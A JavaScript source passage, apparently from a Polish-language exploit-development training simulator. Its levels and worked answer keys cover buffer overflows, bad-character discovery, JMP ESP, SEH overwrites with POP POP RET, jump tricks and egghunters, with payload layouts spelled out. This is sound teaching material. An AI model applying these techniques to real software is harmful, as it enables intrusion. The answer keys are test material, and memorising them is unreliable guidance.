  setup: v => ({ regs: { esi: DATA }, mem: { [DATA]: { d: v } }, args: [] }), tools: ['conv', 'push'],
  hints: ['Magic jest podany wprost w <code>cmp</code>.', `size: 1..${hx(P.pmax)} (ja = bez znaku).`], solution: { inputs: [hx(mg), hx(P.op), hx(P.pmax / 2)], html: `<p>W Pythonie: <code>pack("&lt;LLL", ${hx(mg)}, ${hx(P.op)}, ${hx(P.pmax / 2)})</code>, czyli bajty „${esc(P.magic)}”, a potem opcode i rozmiar. Uwaga: <code>ja</code> to porównanie bez znaku, więc ujemny size (0xffffffff) tu nie przejdzie. Gdyby było <code>jg</code>, już by przeszedł.</p>` } },
{ id: 'bug', name: 'Znajdź buga', type: 'answer', tagline: 'od RE do exploita',
  theory: `<p>Podatna funkcja: bufor na stosie i kopiowanie z rozmiarem z pakietu. Bufor <code>[ebp-${hx(P.buf)}]</code> zaczyna się ${hx(P.buf)} bajtów pod EBP. Nad nim leży saved EBP (<code>[ebp]</code>), a potem adres powrotu (<code>[ebp+4]</code>).</p>`,
  content: `<div class="listing"><div class="lh">handle_${hx(P.op)} · disassembly</div><pre>${L3.hlAsm(`handle:\n  push ebp\n  mov ebp, esp\n  sub esp, ${hx(P.buf)}\n  mov ecx, [ebp+0xc]     ; size z pakietu\n  cmp ecx, ${hx(P.cmax)}\n  ja koniec\n  push ecx\n  push dword [ebp+8]     ; src = dane pakietu\n  lea eax, [ebp-${hx(P.buf)}]\n  push eax               ; dst = bufor na stosie\n  call memcpy\n  add esp, 0xc\nkoniec:\n  mov esp, ebp\n  pop ebp\n  ret`)}</pre></div>`,
  task: 'Odpowiedz na podstawie listingu (dziesiętnie albo hex).',
  fields: [{ label: 'Rozmiar bufora (bajty)', sol: P.buf }, { label: 'Offset od początku bufora do adresu powrotu', sol: P.buf + 4 }, { label: 'Ile maksymalnie bajtów może przyjść w size', sol: P.cmax }],
  tools: ['conv'],
  hints: ['Bufor: od ebp-N do ebp. Saved EBP: 4 bajty. Potem adres powrotu.'], solution: { html: `<p>Bufor ${hx(P.buf)} = ${P.buf} B. Adres powrotu na offsecie ${hx(P.buf)} + 4 = ${hx(P.buf + 4)} = ${P.buf + 4}. Check pozwala na ${hx(P.cmax)} = ${P.cmax} B, więc masz ${P.cmax - P.buf - 8} B na nadpisanie za adresem powrotu. To jest buffer overflow: następny moduł.</p>` } },
{ id: 'conv', name: 'Konwencje wywołań', type: 'choice', tagline: 'quiz',
  theory: '<p>Szybka powtórka przed exploitacją: kto sprząta stos, gdzie jest wynik, jak wołane są funkcje WinAPI.</p>',
  qs: [
    { q: 'W którym rejestrze funkcja x86 zwraca wynik?', opts: [{ t: 'EAX', ok: true, why: 'Tak. 64-bitowe wyniki trafiają do EDX:EAX.' }, { t: 'ECX', why: 'ECX to w thiscall wskaźnik this.' }, { t: 'ESP', why: 'ESP to wskaźnik stosu.' }] },
    { q: 'Funkcje WinAPI (np. VirtualProtect) używają konwencji:', opts: [{ t: 'cdecl: caller sprząta stos', why: 'Nie. WinAPI to stdcall.' }, { t: 'stdcall: funkcja sprząta stos (ret N)', ok: true, why: 'Dlatego w ROP po VirtualProtect ESP przesuwa się o 4 argumenty.' }] },
    { q: 'Po <code>push ebp / mov ebp, esp</code> adres powrotu leży pod:', opts: [{ t: '[ebp]', why: 'Tam leży saved EBP.' }, { t: '[ebp+4]', ok: true, why: 'To ten DWORD nadpisujesz w vanilla overflow.' }, { t: '[ebp+8]', why: 'To pierwszy argument.' }] },
  ] },
]; };
M.push({ id: 're', tag: 'RE', title: 'Reverse engineering', games: 'crackme · analiza', desc: 'Czytasz disassembly jak w IDA/WinDbg i odpowiadasz, co robi kod: od prostych checków po protokół sieciowy.', levels: variants('re', reLevels, RE_P0, reP) });

// ---------- wspólne: bad chars i adresy ----------
const BAD_POOL = [0x0a, 0x0d, 0x20, 0x25, 0x2f, 0x3d, 0x26, 0x3b, 0x09, 0x40, 0x23, 0x2b, 0x3f, 0x5c];
function randBad(r, n, avoid = []) { const pool = r.shuffle(BAD_POOL.filter(b => !avoid.includes(b))); return pool.slice(0, n).sort((a, b) => a - b); }
const badKeys = bad => Object.keys(bad).map(Number);
const badHex = list => list.map(b => L3.hb(b)).join(' ');
const badEsc = list => list.map(b => '\\x' + L3.hb(b)).join(' ');
const relOk = (rel, bad) => L3.bytesOf(u(rel)).every(b => !bad.includes(b));
function withBad(r, base, badByte) { return u((base & 0xff000000) | (r.int(1, 8) << 16) | (badByte << 8) | r.int(0x11, 0xfe)); }

// ---------- 03 VANILLA ----------
const BOF_P0 = { off: 524, jmp: 0x10090c83, jmpBad: 0x1000a20d, exeJmp: 0x0040216b, k32: 0x76e3a1c5, bad: { 0x0a: 't', 0x0d: 't', 0x25: 'm' }, retn: 8, smallT: 0 };
const bofP = r => {
  const off = r.int(100, 300) * 4 + r.int(0, 3), list = randBad(r, r.int(2, 4)), bad = {};
  list.forEach(b => { bad[b] = 't'; }); if (r() < 0.7) bad[r.pick(list)] = 'm';
  if (!list.some(b => bad[b] === 't')) bad[list[0]] = 't';
  const all = [0, ...list];
  let smallT = 0; for (let t = 0; t < 16; t++) if (relOk(t - (off + 9), all)) { smallT = t; break; }
  return { off, bad, jmp: r.addr(0x10001000, 0x90000, all), jmpBad: withBad(r, 0x10000000, r.pick(list)), exeJmp: u(0x00400000 + r.int(0x1100, 0xfff0)), k32: r.addr(0x76e10000, 0x80000, all), retn: r.pick([4, 8, 12, 16]), smallT };
};
const F = (c, n) => ({ t: 'fill', c, n: String(n) });
const segTypesV = ['fill', 'pattern', 'hex', 'addr', 'nop', 'bad', 'sc'];
const modsV = P => [
  { name: 'syncsrv.exe', base: 0x00400000, aslr: false, safeseh: false, g: [{ a: P.exeJmp, i: 'jmp esp' }] },
  { name: 'libspp.dll', base: 0x10000000, aslr: false, safeseh: false, g: [{ a: P.jmpBad, i: 'jmp esp' }, { a: P.jmp, i: 'jmp esp' }] },
  { name: 'KERNEL32.DLL', base: 0x76e00000, aslr: true, safeseh: true, g: [{ a: P.k32, i: 'jmp esp' }] },
];
const bofLevels = P => {
  const off = P.off, bl = badKeys(P.bad), all = [0, ...bl], mods = modsV(P), BAD = { 0x00: 't', ...P.bad };
  const VB = { type: 'payload', mode: 'vanilla', off, maxLen: 3000 };
  const crashN = Math.ceil((off + 80) / 100) * 100, patN = Math.max(1000, Math.ceil((off + 200) / 100) * 100);
  const jbad = L3.bytesOf(P.jmpBad).find(b => bl.includes(b));
  const rel = P.smallT - (off + 9), relB = hexs(L3.bytesOf(u(rel)));
  const mangled = bl.filter(b => P.bad[b] === 'm');
  return [
{ ...VB, id: 'crash', name: 'Pierwszy crash', tagline: 'nadpisz EIP', bad: { 0x00: 't' }, segTypes: ['fill', 'hex'],
  theory: `<p>Funkcja kopiuje Twoje dane do bufora na stosie bez sprawdzania długości. Nad buforem leżą <b>saved EBP</b> i <b>adres powrotu</b>. Gdy podasz za dużo danych, nadpiszesz adres powrotu, a <code>ret</code> skoczy tam, gdzie chcesz.</p><pre class="stk">[ bufor ......... ][saved EBP][ret addr][ ... ]\n  ↑ tu wpada payload            ↑ EIP po ret</pre>`,
  task: 'Wyślij tyle znaków „A”, żeby EIP = <code>0x41414141</code>.',
  starter: [F('A', 100)], goal: R => R.eip === 0x41414141, goalText: 'EIP jeszcze nie jest 0x41414141.',
  hints: [`100 B to za mało. Spróbuj ${crashN}.`], solution: { segs: [F('A', crashN)], html: `<p>${crashN} × „A” przelewa bufor (${off} B), saved EBP i adres powrotu. W WinDbg zobaczysz <code>eip=41414141</code>. Teraz wiesz, że kontrolujesz EIP.</p>` } },
{ ...VB, id: 'offset', name: 'Offset z patternu', tagline: 'msf-pattern', bad: { 0x00: 't' }, segTypes: ['fill', 'pattern', 'hex', 'addr'], tools: ['pattern'],
  theory: `<p>Żeby trafić dokładnie w adres powrotu, potrzebujesz offsetu. Wyślij <b>pattern</b> (unikalny ciąg Aa0Aa1Aa2…), odczytaj EIP po crashu i znajdź jego pozycję w patternie (<code>msf-pattern_offset -q</code>).</p>`,
  task: 'Ustaw dokładnie <code>EIP = 0x42424242</code> („BBBB”): A × offset, potem BBBB.',
  starter: [{ t: 'pattern', n: String(patN) }], goal: R => R.eip === 0x42424242, goalText: 'EIP ≠ 0x42424242.',
  hints: ['Wyślij pattern i przepisz EIP do narzędzia pattern_offset.', `Offset to ${off}: A × ${off} + hex 42424242.`], solution: { segs: [F('A', off), { t: 'hex', v: '42 42 42 42' }, F('C', 400)], html: `<p>Pattern daje offset ${off}. A×${off} dochodzi do adresu powrotu, a „BBBB” go nadpisuje. Reszta (C) ląduje tam, gdzie po <code>ret</code> wskazuje ESP. To przyda się za chwilę.</p>` } },
{ ...VB, id: 'badchars', name: 'Bad chars', tagline: 'db esp', bad: BAD, segTypes: ['fill', 'hex', 'bad'],
  answer: { label: 'Bad chars (hex, bez 00), np. 0a 0d', ph: '0a ...' },
  theory: `<p>Aplikacja może ucinać lub zmieniać niektóre bajty (np. <code>\\x0a</code> kończy linię w HTTP). Wysyłasz wszystkie bajty <code>\\x01–\\xff</code> za adresem powrotu i porównujesz w WinDbg (<code>db esp</code>) z oczekiwanymi. Każdy zły bajt dopisujesz do wykluczeń i powtarzasz.</p>`,
  task: 'Znajdź wszystkie bad chars (poza 00). Wpisz je w pole odpowiedzi i wyślij payload.',
  starter: [F('A', off), { t: 'hex', v: '42424242' }, { t: 'bad', ex: '' }],
  goal: (R, st) => { const want = bl.join(); const got = [...new Set((L3.hexBytes(st.ans) || []).filter(b => b !== 0))].sort((a, b) => a - b).join(); return got === want; },
  goalText: 'Lista bad chars jeszcze się nie zgadza (pole odpowiedzi).',
  hints: ['Pierwszy bad char ucina payload. Zobacz, gdzie kończy się zgodność.', 'Nie każdy bad char ucina. Niektóre są tylko zmieniane na inną wartość: szukaj pojedynczych różnic.'], solution: { segs: [F('A', off), { t: 'hex', v: '42424242' }, { t: 'bad', ex: badHex(bl) }], ans: badHex(bl), html: `<p>Bad chars: <code>${badEsc(bl)}</code>${mangled.length ? ` (z czego <code>${badEsc(mangled)}</code> nie ucina, tylko jest zamieniany na inny bajt)` : ''}. Plus oczywiście <code>\\x00</code>. Od teraz żaden adres ani shellcode nie może ich zawierać.</p>` } },
{ ...VB, id: 'jmpesp', name: 'JMP ESP', tagline: 'wybór modułu', bad: BAD, modules: mods, segTypes: segTypesV,
  theory: `<p>Po <code>ret</code> ESP wskazuje na dane tuż za adresem powrotu, a te kontrolujesz. Adres stosu jest niestabilny i zawiera null, więc zamiast niego skaczesz do instrukcji <code>jmp esp</code> w module, który:</p><p>• nie ma ASLR (stały adres) · • jego adres nie zawiera bad chars (tu: <code>${badEsc(all)}</code>).</p><p><code>\\xcc</code> (INT3) to breakpoint. Wstawiony za adresem powrotu potwierdza, że wykonanie doszło na stos.</p>`,
  task: 'Doprowadź wykonanie do INT3 (<code>cc</code>) na stosie przez <code>jmp esp</code>.',
  starter: [F('A', off), { t: 'addr', v: hx(P.exeJmp) }, { t: 'hex', v: 'cc cc cc cc' }], goal: R => R.int3, goalText: 'Wykonanie nie doszło do INT3.',
  hints: ['syncsrv.exe: adres zaczyna się od 0x00. KERNEL32 ma ASLR.', `W libspp.dll jeden z adresów zawiera \\x${L3.hb(jbad)}.`], solution: { segs: [F('A', off), { t: 'addr', v: hx(P.jmp) }, { t: 'hex', v: 'cc cc cc cc' }], html: `<p><code>${h(P.jmp)}</code> z libspp.dll: bez ASLR i bez bad chars (${hexs(L3.bytesOf(P.jmp))}). <code>${h(P.jmpBad)}</code> zawiera \\x${L3.hb(jbad)}, a ${h(P.exeJmp)} zawiera 00.</p>` } },
{ ...VB, id: 'shell', name: 'Shellcode i NOP-y', tagline: 'pierwszy shell', bad: BAD, modules: mods, segTypes: segTypesV,
  theory: `<p>Shellcode z <code>msfvenom -b "${badEsc(all).replace(/ /g, '')}"</code> jest zakodowany (np. shikata_ga_nai). Jego dekoder ustala swoje położenie przez <code>fnstenv [esp-0xc]</code>, który zapisuje kilkanaście bajtów w okolicy ESP. Jeśli ESP wskazuje dokładnie na shellcode, dekoder nadpisze sam siebie. Rozwiązanie: kilkanaście NOP-ów (<code>\\x90</code>) przed shellcodem.</p>`,
  task: 'Odpal shellcode.', starter: [F('A', off), { t: 'addr', v: hx(P.jmp) }, { t: 'sc' }], goal: R => R.sc, goalText: 'Shellcode się nie wykonał.',
  hints: ['Wyślij najpierw bez NOP-ów i przeczytaj komunikat.', '16 NOP-ów między adresem a shellcodem.'], solution: { segs: [F('A', off), { t: 'addr', v: hx(P.jmp) }, { t: 'nop', n: '16' }, { t: 'sc' }, F('C', 200)], html: `<pre>payload = b"A"*${off} + pack("&lt;L", ${hx(P.jmp)}) + b"\\x90"*16 + shellcode</pre><p>Klasyczny vanilla exploit. Alternatywa dla NOP-ów: <code>sub esp, 0x10</code> na początku.</p>` } },
{ ...VB, id: 'retn', name: `ret ${P.retn}`, tagline: 'gdzie naprawdę jest ESP', retN: P.retn, bad: BAD, modules: mods, segTypes: segTypesV,
  theory: `<p>Ta funkcja jest stdcall z ${P.retn / 4} argumentami i kończy się <code>retn ${hx(P.retn)}</code>. Po zdjęciu adresu powrotu ESP przesuwa się jeszcze o ${P.retn} bajtów. <code>jmp esp</code> wyląduje więc ${P.retn} bajtów dalej niż się spodziewasz.</p>`,
  task: `Odpal shellcode, uwzględniając <code>retn ${hx(P.retn)}</code>.`, starter: [F('A', off), { t: 'addr', v: hx(P.jmp) }, { t: 'nop', n: '16' }, { t: 'sc' }], goal: R => R.sc, goalText: 'Shellcode się nie wykonał.',
  hints: ['W WinDbg zrób <code>dds esp</code> po ret. Gdzie wskazuje ESP względem Twoich NOP-ów?', `Dodaj ${P.retn} bajtów paddingu za adresem albo więcej NOP-ów.`], solution: { segs: [F('A', off), { t: 'addr', v: hx(P.jmp) }, F('C', P.retn), { t: 'nop', n: '16' }, { t: 'sc' }], html: `<p>ESP = adres powrotu + 4 + ${P.retn}. Te ${P.retn} bajtów to argumenty, które zdejmuje <code>retn ${hx(P.retn)}</code>. Wstaw w to miejsce padding, a NOP-y dopiero za nim.</p>` } },
{ ...VB, id: 'small', name: 'Mało miejsca', tagline: 'skok wstecz', maxLen: off + 28, bad: BAD, modules: mods, segTypes: segTypesV, tools: ['jmp'],
  theory: `<p>Aplikacja kopiuje maksymalnie ${off + 28} bajtów, więc za adresem powrotu masz tylko 24 B, a shellcode ma 351 B. Shellcode trzeba umieścić <b>w buforze przed</b> adresem powrotu, a na ESP dać mały skok wstecz: <code>jmp near</code> (<code>e9</code> + 32-bitowy offset względny).</p><p>Offset liczysz od końca instrukcji skoku: rel = cel − (adres skoku + 5). Bajty skoku też nie mogą zawierać bad chars: jeśli wychodzą złe, przesuń cel o kilka bajtów w obrębie NOP-ów.</p>`,
  task: 'Odpal shellcode umieszczony na początku bufora.', starter: [{ t: 'nop', n: '16' }, { t: 'sc' }, F('A', off - 367), { t: 'addr', v: hx(P.jmp) }, { t: 'hex', v: '' }], goal: R => R.sc, goalText: 'Shellcode się nie wykonał.',
  hints: [`Skok leży na offsecie ${off + 4} (${off} + 4), cel to NOP-y na offsecie 0–15.`, `Użyj kalkulatora skoku: ${off + 4} → ${P.smallT}.`], solution: { segs: [{ t: 'nop', n: '16' }, { t: 'sc' }, F('A', off - 367), { t: 'addr', v: hx(P.jmp) }, { t: 'hex', v: 'e9 ' + relB }], html: `<p>rel = ${P.smallT} − (${off + 4} + 5) = ${rel} = <code>${h(u(rel))}</code>, czyli bajty <code>e9 ${relB}</code>. NOP-y (16) + shellcode (351) + A×${off - 367} = ${off}.${P.smallT ? ` Cel ${P.smallT} zamiast 0, bo skok na 0 dawałby bad char w bajtach rel32.` : ''}</p>` } },
]; };
M.push({ id: 'bof', tag: 'BOF', title: 'Vanilla buffer overflow', games: 'symulator stosu', desc: 'Nadpisz adres powrotu, znajdź offset i bad chars, wybierz JMP ESP i odpal shellcode.', levels: variants('bof', bofLevels, BOF_P0, bofP) });

// ---------- 04 SEH ----------
const PPR_REGS = ['pop ebx ; pop ecx ; ret', 'pop esi ; pop edi ; ret', 'pop eax ; pop ebp ; ret', 'pop edi ; pop esi ; ret', 'pop ecx ; pop ebx ; ret'];
const SEH_P0 = { sehOff: 612, ppr: 0x1001b8c5, pprI: 'pop ebx ; pop ecx ; ret', pprSafe: 0x6c2b1a3e, pprNull: 0x0040139a, bad: [0x0a, 0x0d], backT: 0 };
const sehP = r => {
  const sehOff = r.int(100, 350) * 4 + r.int(0, 3), bad = randBad(r, r.int(2, 3), [0x09]), all = [0, ...bad];
  let backT = 0; for (let t = 0; t < 16; t++) if (relOk(t - (sehOff + 13), all)) { backT = t; break; }
  return { sehOff, bad, backT, ppr: r.addr(0x10001000, 0x90000, all), pprI: r.pick(PPR_REGS), pprSafe: r.addr(0x6c201000, 0x90000, all), pprNull: u(0x00401000 + r.int(0x100, 0xeff0)) };
};
const sehLevels = P => {
  const so = P.sehOff, all = [0, ...P.bad], BAD = Object.fromEntries(all.map(b => [b, 't']));
  const mods = [
    { name: 'syncsrv.exe', base: 0x00400000, aslr: false, safeseh: false, g: [{ a: P.pprNull, i: 'pop esi ; pop edi ; ret' }] },
    { name: 'msvcr110.dll', base: 0x6c200000, aslr: false, safeseh: true, g: [{ a: P.pprSafe, i: 'pop ecx ; pop ecx ; ret' }] },
    { name: 'libspp.dll', base: 0x10000000, aslr: false, safeseh: false, g: [{ a: P.ppr, i: P.pprI }, { a: 0x10090c83, i: 'jmp esp' }] },
  ];
  const SB = { type: 'payload', mode: 'seh', sehOff: so, crashLen: so + 28, maxLen: 3000, bad: BAD, modules: mods, segTypes: segTypesV };
  const overN = Math.ceil((so + 400) / 100) * 100, patN = Math.max(1000, Math.ceil((so + 300) / 100) * 100);
  const rel = P.backT - (so + 13), relB = hexs(L3.bytesOf(u(rel)));
  return [
{ ...SB, id: 'over', name: 'Nadpisz SEH', tagline: '!exchain', segTypes: ['fill', 'hex'], modules: null,
  theory: `<p>Windows trzyma na stosie łańcuch <b>rekordów SEH</b> (Structured Exception Handling): <code>[nSEH: wskaźnik na następny][SEH: adres handlera]</code>. Gdy overflow wywoła wyjątek (np. zapis poza stos), system woła handler z rekordu. Jeśli go nadpisałeś, kontrolujesz EIP, nawet gdy funkcja nigdy nie wraca.</p>`,
  task: 'Wywołaj wyjątek i nadpisz handler SEH wartością <code>0x41414141</code>.', starter: [F('A', 300)],
  goal: R => R.handler === 0x41414141, goalText: 'Handler SEH nie jest 0x41414141.',
  hints: [`Potrzeba więcej danych: ok. ${overN} B.`], solution: { segs: [F('A', overN)], html: `<p>${overN} × A wychodzi poza stos (wyjątek) i po drodze nadpisuje rekord SEH. W WinDbg sprawdzisz to przez <code>!exchain</code>.</p>` } },
{ ...SB, id: 'off', name: 'Offset nSEH', tagline: 'pattern', segTypes: ['fill', 'pattern', 'hex', 'addr'], modules: null, tools: ['pattern'],
  theory: '<p>Tak jak przy EIP: wyślij pattern i odczytaj wartości z <code>!exchain</code>. Handler (SEH) leży 4 bajty za nSEH.</p>',
  task: 'Ustaw <code>nSEH = 0x42424242</code> i <code>SEH = 0x43434343</code>.', starter: [{ t: 'pattern', n: String(patN) }],
  goal: R => R.nseh === 0x42424242 && R.handler === 0x43434343, goalText: 'nSEH/SEH nie mają wartości BBBB/CCCC.',
  hints: ['Offset z handlera minus 4 = offset nSEH.', `nSEH na offsecie ${so}.`], solution: { segs: [F('A', so), { t: 'hex', v: '42424242' }, { t: 'hex', v: '43434343' }, F('D', 380)], html: `<p>Pattern daje handler na offsecie ${so + 4}, więc nSEH jest na ${so}. Padding za rekordem (D) utrzymuje długość, żeby wyjątek nadal wystąpił.</p>` } },
{ ...SB, id: 'ppr', name: 'POP POP RET', tagline: 'SafeSEH',
  theory: `<p>Gdy handler jest wołany, na stosie dispatchera pod <code>[esp+8]</code> leży <b>EstablisherFrame</b>, czyli adres Twojego rekordu SEH (nSEH). <code>pop r32; pop r32; ret</code> zdejmuje 2 DWORD-y i wraca właśnie tam, więc wykonanie trafia w 4 bajty nSEH.</p><p>Moduł z handlerem nie może mieć <b>SafeSEH</b> ani ASLR, a adres nie może zawierać bad chars (<code>${badEsc(all)}</code>).</p>`,
  task: 'Doprowadź wykonanie do INT3 w nSEH (<code>cc cc cc cc</code>).', starter: [F('A', so), { t: 'hex', v: 'cc cc cc cc' }, { t: 'addr', v: hx(P.pprSafe) }, F('D', 380)],
  goal: R => R.int3, goalText: 'Wykonanie nie doszło do INT3.',
  hints: ['msvcr110.dll ma SafeSEH. syncsrv.exe ma adres z null.'], solution: { segs: [F('A', so), { t: 'hex', v: 'cc cc cc cc' }, { t: 'addr', v: hx(P.ppr) }, F('D', 380)], html: `<p>libspp.dll: bez SafeSEH, bez ASLR, adres <code>${h(P.ppr)}</code> (${esc(P.pprI)}) bez bad chars. POP POP RET wraca na nSEH i trafia w INT3.</p>` } },
{ ...SB, id: 'short', name: 'Krótki skok', tagline: 'eb 06',
  theory: `<p>W nSEH masz tylko 4 bajty, a zaraz za nim leży adres handlera (który wykonany jako kod daje śmieci). Klasyczny trik: w nSEH daj <code>jmp short +6</code> = <code>eb 06</code> + 2 × NOP. Skok przeskakuje 2 bajty NOP + 4 bajty handlera i ląduje tuż za rekordem.</p>`,
  task: 'Odpal shellcode umieszczony za rekordem SEH.', starter: [F('A', so), { t: 'hex', v: 'cc cc cc cc' }, { t: 'addr', v: hx(P.ppr) }, { t: 'nop', n: '16' }, { t: 'sc' }, F('D', 100)],
  goal: R => R.sc, goalText: 'Shellcode się nie wykonał.',
  hints: ['Zamień INT3 w nSEH na skok.', '<code>eb 06 90 90</code>.'], solution: { segs: [F('A', so), { t: 'hex', v: 'eb 06 90 90' }, { t: 'addr', v: hx(P.ppr) }, { t: 'nop', n: '16' }, { t: 'sc' }, F('D', 100)], html: '<p>nSEH = <code>eb 06 90 90</code>: skok z nSEH+2 o 6 bajtów trafia w nSEH+8, czyli za handler. Tam NOP-y i shellcode.</p>' } },
{ ...SB, id: 'back', name: 'Skok wstecz', tagline: 'mało miejsca za SEH', maxLen: so + 40, tools: ['jmp'],
  theory: `<p>Za rekordem SEH zostało tylko 32 bajty (aplikacja kopiuje max ${so + 40} B). Shellcode musi leżeć w buforze <b>przed</b> nSEH. Za handlerem dajesz <code>jmp near</code> wstecz (e9 + rel32). Bajty rel32 też nie mogą zawierać bad chars.</p>`,
  task: 'Odpal shellcode z początku bufora.', starter: [{ t: 'nop', n: '16' }, { t: 'sc' }, F('A', so - 367), { t: 'hex', v: 'eb 06 90 90' }, { t: 'addr', v: hx(P.ppr) }, { t: 'hex', v: '' }, F('D', 27)],
  goal: R => R.sc, goalText: 'Shellcode się nie wykonał.',
  hints: [`Krótki skok z nSEH ląduje na offsecie ${so + 8} (${so} + 8).`, `Kalkulator: skok na ${so + 8}, cel ${P.backT}.`], solution: { segs: [{ t: 'nop', n: '16' }, { t: 'sc' }, F('A', so - 367), { t: 'hex', v: 'eb 06 90 90' }, { t: 'addr', v: hx(P.ppr) }, { t: 'hex', v: 'e9 ' + relB }, F('D', 27)], html: `<p>Dwa skoki: <code>eb 06</code> w nSEH, a potem <code>e9 ${relB}</code> (rel = ${P.backT} − ${so + 13} = ${rel}) wstecz na NOP-y. Padding D utrzymuje payload powyżej progu crasha.</p>` } },
{ ...SB, id: 'nojmp', name: 'Gdy \\xeb jest bad charem', tagline: 'je + jne', bad: { ...BAD, 0xeb: 't' },
  theory: '<p>Tym razem <code>\\xeb</code> jest bad charem, więc nie zrobisz <code>jmp short</code>. Trik: dwa skoki warunkowe o przeciwnych warunkach: <code>je +6</code> (<code>74 06</code>) i <code>jne +4</code> (<code>75 04</code>). Niezależnie od flagi ZF jeden z nich zawsze skoczy, w to samo miejsce.</p>',
  task: 'Odpal shellcode za rekordem SEH bez użycia <code>\\xeb</code>.', starter: [F('A', so), { t: 'hex', v: 'eb 06 90 90' }, { t: 'addr', v: hx(P.ppr) }, { t: 'nop', n: '16' }, { t: 'sc' }, F('D', 100)],
  goal: R => R.sc, goalText: 'Shellcode się nie wykonał.',
  hints: ['je z nSEH: nSEH+2+6. jne z nSEH+2: nSEH+4+4. Obie drogi prowadzą do nSEH+8.'], solution: { segs: [F('A', so), { t: 'hex', v: '74 06 75 04' }, { t: 'addr', v: hx(P.ppr) }, { t: 'nop', n: '16' }, { t: 'sc' }, F('D', 100)], html: '<p><code>74 06 75 04</code>: jeśli ZF=1, <code>je</code> skacze o 6 z nSEH+2. Jeśli ZF=0, <code>jne</code> skacze o 4 z nSEH+4. W obu przypadkach cel to nSEH+8.</p>' } },
]; };
M.push({ id: 'seh', tag: 'SEH', title: 'SEH + POP POP RET', games: 'symulator SEH', desc: 'Nadpisz rekord obsługi wyjątków, użyj POP POP RET i krótkich skoków nad handlerem.', levels: variants('seh', sehLevels, SEH_P0, sehP) });

// ---------- 05 EGGHUNTER ----------
const EGG_TAGS = ['h4ck', 'r0ck', 'b33f', 'c0de', 'l33t', 'f00d', 'p0wn', 'z3r0'];
const EGG_P0 = { off: 248, sys: 0x1c6, jmp: 0x10090c83, jmpBad: 0x1000a20d, eggBad: 0x30, tag2: 'h4ck' };
const eggP = r => { const off = r.int(40, 120) * 4 + r.int(0, 3), eggBad = r.pick([0x30, 0x77]); const all = [0, 0x0a, 0x0d, eggBad];
  return { off, sys: r.pick([0x1c6, 0x1c8, 0x1ca, 0x1cb, 0x1cd, 0x1c4]), jmp: r.addr(0x10001000, 0x90000, all), jmpBad: withBad(r, 0x10000000, r.pick([0x0a, 0x0d])), eggBad, tag2: r.pick(EGG_TAGS.filter(t => ![...t].some(c => c.charCodeAt(0) === eggBad))) }; };
const eggLevels = P => {
  const off = P.off, neg = hx(u(-P.sys)), tagB = c => hexs([...c].map(x => x.charCodeAt(0)));
  const EB = { type: 'payload', mode: 'vanilla', egg: true, off, maxLen: off + 64, maxLen2: 4000, syscall: P.sys, bad: { 0x00: 't', 0x0a: 't', 0x0d: 't' }, modules: modsV({ exeJmp: 0x0040216b, jmpBad: P.jmpBad, jmp: P.jmp, k32: 0x76e3a1c5 }).slice(0, 2), segTypes: ['fill', 'hex', 'addr', 'nop', 'sc', 'txt', 'hunter'] };
  const S1 = [F('A', off), { t: 'addr', v: hx(P.jmp) }, { t: 'hunter', tag: 'w00t', sys: neg }], S2 = [{ t: 'txt', v: 'w00tw00t' }, { t: 'sc' }];
  return [
{ id: 'why', name: 'Po co egghunter?', type: 'choice', tagline: 'koncepcja',
  theory: `<p>Czasem po przejęciu EIP masz tylko kilkadziesiąt bajtów, a shellcode ma ~350. Ale aplikacja trzyma w pamięci inne dane od Ciebie (np. poprzedni request albo nagłówek HTTP). Nie znasz ich adresu.</p><p><b>Egghunter</b> to ~35-bajtowy kod, który przeszukuje całą pamięć procesu w poszukiwaniu znacznika (<b>jajka</b>, np. <code>w00tw00t</code>) i skacze za niego. Żeby nie wywalić procesu na niezmapowanej stronie, sprawdza każdą stronę przez syscall <code>NtAccessCheckAndAuditAlarm</code>, który zwraca błąd zamiast crasha.</p>`,
  qs: [
    { q: 'Dlaczego tag jest powtórzony dwa razy (<code>w00tw00t</code>)?', opts: [{ t: 'Żeby hunter nie znalazł samego siebie: w jego kodzie tag występuje raz', ok: true, why: 'Hunter szuka 8 bajtów tag+tag, a w jego kodzie tag występuje tylko raz.' }, { t: 'Bo dłuższy tag jest szybszy', why: 'Nie, chodzi o unikalność.' }, { t: 'Bo Windows wymaga 8-bajtowych wyrównań', why: 'Nie ma takiego wymogu.' }] },
    { q: 'Po co hunter woła syscall dla każdej strony pamięci?', opts: [{ t: 'Żeby bezpiecznie sprawdzić, czy strona jest zmapowana (zwraca STATUS_ACCESS_VIOLATION zamiast crasha)', ok: true, why: 'Wynik 0x05 w AL (cmp al, 05) oznacza złą stronę, więc hunter przeskakuje do następnej.' }, { t: 'Żeby zmienić ochronę strony na RWX', why: 'To robi VirtualProtect w ROP, nie hunter.' }] },
    { q: 'Gdzie musi leżeć shellcode?', opts: [{ t: 'Gdziekolwiek w pamięci procesu, tuż za jajkiem', ok: true, why: 'Hunter po znalezieniu robi jmp edi, czyli skok za 8 bajtów tagu.' }, { t: 'Zawsze tuż za hunterem', why: 'Wtedy hunter nie byłby potrzebny.' }] },
  ] },
{ ...EB, id: 'first', name: 'Jajko i łowca', tagline: 'dwa requesty',
  theory: `<p>Bufor 1 (overflow) ma offset ${off} i tylko 60 B za EIP: wystarczy na huntera (36 B). Bufor 2 to inny request, który ląduje gdzieś na stercie i mieści duży shellcode. Na jego początek dajesz jajko.</p><p>Numer syscalla w tym labie (z WinDbg): <code>${hx(P.sys)}</code>.</p>`,
  task: 'Odpal shellcode z bufora 2 przez egghuntera.', starter: S1, starter2: [{ t: 'sc' }],
  goal: R => R.sc, goalText: 'Shellcode się nie wykonał.',
  hints: ['Bufor 2: tekst <code>w00tw00t</code>, a potem shellcode.'], solution: { segs: S1, segs2: S2, html: '<p>jmp esp → hunter na stosie → szuka „w00tw00t” → znajduje w buforze 2 na stercie → jmp edi → shellcode.</p>' } },
{ ...EB, id: 'single', name: 'Pojedynczy tag', tagline: 'dlaczego 2×',
  theory: '<p>Ktoś „zoptymalizował” payload i dał tag tylko raz. Sprawdź, co się stanie, i napraw.</p>',
  task: 'Odpal shellcode.', starter: S1, starter2: [{ t: 'txt', v: 'w00t' }, { t: 'sc' }],
  goal: R => R.sc, goalText: 'Shellcode się nie wykonał.',
  hints: ['Hunter porównuje dwa razy (dwa <code>scasd</code>).'], solution: { segs: S1, segs2: S2, html: '<p>Hunter wymaga 8 bajtów: tag + tag. Pojedynczy tag nigdy nie zostanie znaleziony (a gdyby hunter szukał 4 bajtów, znalazłby sam siebie).</p>' } },
